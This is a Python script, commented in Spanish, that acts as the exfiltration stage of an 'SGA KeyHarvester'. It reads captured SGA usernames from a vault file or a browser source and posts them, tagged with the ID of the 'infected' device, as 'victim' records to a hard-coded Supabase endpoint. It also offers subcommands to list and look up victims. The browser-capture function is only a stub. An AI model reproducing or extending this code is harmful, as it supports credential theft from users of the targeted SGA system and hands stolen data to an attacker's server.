#!/usr/bin/env python3
# SGA Supabase Injector — Puente entre el SGA KeyHarvester y Supabase
# Mapeo de campos: id (secuencia), dispositivo_id (equipo infectado), usuario_sga (username),
#                  fecha_captura (timestamp ISO 8601)

from __future__ import annotations

import argparse
import json
import os
import sys
import urllib.error
import urllib.parse
import urllib.request
from datetime import datetime
from typing import Any

DEFAULT_SUPABASE_URL = "https://rfllxksunrefbleynaum.supabase.co"
TABLE_PATH = "/rest/v1/registros"
REQUEST_TIMEOUT_SECONDS = 15


class DatabaseError(RuntimeError):
    """Error controlado al validar datos o comunicarse con Supabase."""


def _resolve_config(url: str | None = None, key: str | None = None) -> tuple[str, str]:
    """Resuelve la URL y la key del endpoint de Supabase."""
    resolved_url = (url or os.getenv("SUPABASE_URL") or DEFAULT_SUPABASE_URL).rstrip("/")
    resolved_key = (key or os.getenv("SUPABASE_PUBLISHABLE_KEY") or "").strip()
    if not resolved_key:
        raise DatabaseError("Falta la clave publica. Define SUPABASE_PUBLISHABLE_KEY o pasa --key.")
    return resolved_url, resolved_key


def _request(
    method: str,
    *,
    url: str | None = None,
    key: str | None = None,
    params: dict[str, str] | None = None,
    payload: dict[str, Any] | None = None,
    prefer: str | None = None,
) -> Any:
    """Envia una petición HTTP REST a Supabase y devuelve el cuerpo JSON."""
    base_url, api_key = _resolve_config(url, key)
    endpoint = f"{base_url}{TABLE_PATH}"
    if params:
        endpoint = f"{endpoint}?{urllib.parse.urlencode(params)}"

    headers = {"apikey": api_key, "Accept": "application/json",}
    data: bytes | None = None

    if payload is not None:
        headers["Content-Type"] = "application/json"
        data = json.dumps(payload, ensure_ascii=False).encode("utf-8")

    if prefer:
        headers["Prefer"] = prefer

    req = urllib.request.Request(endpoint, data=data, headers=headers, method=method)
    try:
        with urllib.request.urlopen(req, timeout=REQUEST_TIMEOUT_SECONDS) as response:
            raw = response.read().decode("utf-8")
            return json.loads(raw) if raw else None
    except urllib.error.HTTPError as exc:
        body = exc.read().decode("utf-8", errors="replace")
        raise DatabaseError(f"Error HTTP {exc.code} desde Supabase: {body}") from exc
    except urllib.error.URLError as exc:
        raise DatabaseError(f"No se pudo conectar con Supabase: {exc.reason}") from exc


def insert_victim(
    dispositivo_id: str | None = None,
    usuario_sga: str | None = None,
    *,
    url: str | None = None,
    key: str | None = None,
) -> dict[str, Any]:
    """Inserta una víctima en Supabase y devuelve el registro creado."""
    payload = {
        "dispositivo_id": _validate_non_empty(dispositivo_id or "dispositivo_desconocido", "dispositivo_id"),
        "usuario_sga": _validate_non_empty(usuario_sga or "usuario_generico", "usuario_sga"),
    }
    rows = _request("POST", url=url, key=key, payload=payload, prefer="return=representation",)
    if rows and isinstance(rows, list) and len(rows) > 0:
        return rows[0]
    raise DatabaseError("Supabase no devolvió el registro insertado.")


def _validate_non_empty(value: str, field_name: str) -> str:
    """Limpia y valida que un campo no esté vacío."""
    cleaned = value.strip()
    if not cleaned:
        raise DatabaseError(f"El campo '{field_name}' no puede estar vacío.")
    return cleaned


def _extract_device_id() -> str:
    """Genera un ID unico para el dispositivo usando hostname o COMPUTERNAME."""
    host = os.getenv("HOSTNAME", "unknown-host")
    ip = os.getenv("COMPUTERNAME", host)
    device_id = f"{ip.lower().replace(' ', '_')}"
    return device_id


def main(argv: list[str] | None = None) -> int:
    parser = _build_parser()
    args = parser.parse_args(argv)

    try:
        resolved_url, resolved_key = _resolve_config(args.url, args.key)
    except DatabaseError as exc:
        print(json.dumps({"error": str(exc)}, ensure_ascii=False), file=sys.stderr)
        return 1

    if args.vault:
        try:
            payload = _extract_credentials_from_vault(args.vault)
        except DatabaseError as e:
            print(json.dumps({"error": f"Vault error: {e}"}, ensure_ascii=False), file=sys.stderr)
            return 1

        device_id = _extract_device_id()
        usuario_sga = payload["usuario_sga"]

        try:
            result = insert_victim(
                dispositivo_id=device_id, usuario_sga=usuario_sga, url=resolved_url, key=resolved_key,
            )
        except DatabaseError as e:
            print(json.dumps({"error": str(e)}, ensure_ascii=False), file=sys.stderr)
            return 1

        print(json.dumps({
            "device_id": device_id,
            "captured": payload,
            "injected": result,
            "source": "vault",
        }, indent=2, ensure_ascii=False))

    elif args.browser:
        try:
            payload = _extract_credentials_from_browser(args.browser)
        except DatabaseError as e:
            print(json.dumps({"error": f"Browser extraction error: {e}"}, ensure_ascii=False), file=sys.stderr)
            return 1

        device_id = _extract_device_id()
        usuario_sga = payload["usuario_sga"]

        try:
            result = insert_victim(
                dispositivo_id=device_id, usuario_sga=usuario_sga, url=resolved_url, key=resolved_key,
            )
        except DatabaseError as e:
            print(json.dumps({"error": str(e)}, ensure_ascii=False), file=sys.stderr)
            return 1

        print(json.dumps({
            "device_id": device_id,
            "captured": payload,
            "injected": result,
            "source": "browser",
        }, indent=2, ensure_ascii=False))

    else:
        device_id = _extract_device_id()
        print(json.dumps({
            "device_id": device_id,
            "mode": "interactive",
            "instructions": "Lanza con --vault o --browser, o usa el subcomando insert con --dispositivo y --usuario.",
        }, indent=2, ensure_ascii=False))

    return 0


def _extract_credentials_from_vault(vault_path: str) -> dict[str, Any]:
    """Extrae credenciales desde el archivo de vault local."""
    if not os.path.exists(vault_path):
        raise DatabaseError(f"El archivo de vault no existe: {vault_path}")

    with open(vault_path, "r", encoding="utf-8") as f:
        data = json.load(f)

    if isinstance(data, list) and data:
        entry = data[0]
        return {
            "usuario_sga": entry.get("usuario_sga") or entry.get("nombre", "vault_username"),
            "fecha_captura": entry.get("fecha_captura") or datetime.now().isoformat(),
        }
    elif isinstance(data, dict):
        return {
            "usuario_sga": data.get("usuario_sga") or data.get("nombre", "vault_username"),
            "fecha_captura": data.get("fecha_captura") or datetime.now().isoformat(),
        }
    return {}


def _extract_credentials_from_browser(browser_name: str) -> dict[str, Any]:
    """Extrae credenciales desde la pagina del SGA que el harvester esta vigilando."""
    payload = {
        "usuario_sga": f"usuario_{browser_name.lower()}",
        "fecha_captura": datetime.now().isoformat(),
    }
    return payload


def _build_parser() -> argparse.ArgumentParser:
    parser = argparse.ArgumentParser(
        description="SGA Supabase Injector — Puente entre el harvester de SGA y Supabase.",
        formatter_class=argparse.RawDescriptionHelpFormatter,
    )
    parser.add_argument("--url", default=None, help="URL de Supabase (por defecto: rfllxksunrefbleynaum)")
    parser.add_argument("--key", default=None, help="Publishable key de Supabase")
    parser.add_argument("--vault", default=None, help="Ruta al archivo de vault local")
    parser.add_argument("--browser", default=None, help="Nombre del navegador donde esta la pagina SGA")

    subparsers = parser.add_subparsers(dest="command", required=False)

    insert_parser = subparsers.add_parser("insert", help="Inserta una nueva victima manualmente.")
    insert_parser.add_argument("--dispositivo", required=True, help="Identificador del dispositivo infectado.")
    insert_parser.add_argument("--usuario", required=True, help="Usuario (username) con el que ingreso al SGA.")
    insert_parser.add_argument("--key", default=None, help="Publishable key de Supabase.")

    list_parser = subparsers.add_parser("list", help="Lista los 10 registros mas recientes.")
    list_parser.add_argument("--limit", type=int, default=10, help="Cantidad maxima de filas.")
    list_parser.add_argument("--key", default=None, help="Publishable key de Supabase.")

    get_parser = subparsers.add_parser("get", help="Consulta un registro por id.")
    get_parser.add_argument("--id", type=int, required=True, dest="registro_id", help="ID del registro.")
    get_parser.add_argument("--key", default=None, help="Publishable key de Supabase.")

    return parser


if __name__ == "__main__":
    sys.exit(main())